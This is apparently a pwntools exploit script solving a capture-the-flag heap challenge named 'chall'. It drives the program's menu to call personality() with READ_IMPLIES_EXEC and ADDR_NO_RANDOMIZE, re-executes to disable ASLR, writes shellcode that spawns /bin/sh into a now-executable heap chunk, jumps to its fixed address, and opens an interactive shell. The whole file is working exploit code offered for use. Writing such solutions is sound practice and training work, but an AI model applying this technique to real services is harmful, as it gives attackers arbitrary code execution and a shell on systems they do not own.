#!/usr/bin/env python3
from pwn import *
context.update(encoding="latin1",bits=64,arch="amd64",os="linux",terminal=["tmux","splitw","-h"])
tube.sla=tube.sendlineafter;tube.sa=tube.sendafter;tube.sl=tube.sendline;tube.ru=tube.recvuntil;tube.rl=tube.recvline;tube.rls=tube.recvlines;tube.rgx=tube.recvregex;tube.inter=tube.interactive;ELF.base=ELF.addr=ELF.address;crit=log.critical
EP = "./chall"

def add(idx, size):
    io.sla(b">> ", b'1')
    io.sla(b": ", str(idx))
    io.sla(b": ", str(size))

def edit(idx, data):
    io.sla(b">> ", b'2')
    io.sla(b": ", str(idx))
    io.sla(b": ", data)

def dell(idx):
    io.sla(b">> ", b'3')
    io.sla(b": ", str(idx))

def execve():
    io.sla(b">> ", b'4')

def arbcall(func):
    io.sla(b">> ", b'5')
    io.sla(b": ", hex(func))

def syscall(nr, arg):
    io.sla(b">> ", b'6')
    io.sla(b": ", hex(nr))
    io.sla(b": ", hex(arg))

dbg='''
# b *calloc
# b *_exit
c
'''
io = (args.GDB and gdb.debug([EP],dbg) or args.LOCAL and process([EP]) or remote(args.IP or "127.0.0.1", int(args.PORT or 6700)))

# dont create heap before execve or before 2nd personality

ADDR_NO_RANDOMIZE = 0x0040000
READ_IMPLIES_EXEC =	0x0400000
# https://man7.org/linux/man-pages/man2/personality.2.html
# https://elixir.bootlin.com/linux/v7.0.6/source/include/uapi/linux/personality.h#L11

syscall(constants.SYS_personality, READ_IMPLIES_EXEC|ADDR_NO_RANDOMIZE)
execve()
# now ASLR is disabled

syscall(constants.SYS_personality, READ_IMPLIES_EXEC|ADDR_NO_RANDOMIZE)
# now every new R** map will be R*X

add(0, 67)# known RWX heap
edit(0, asm(shellcraft.sh()))

arbcall(0x55555555a010)

io.inter()
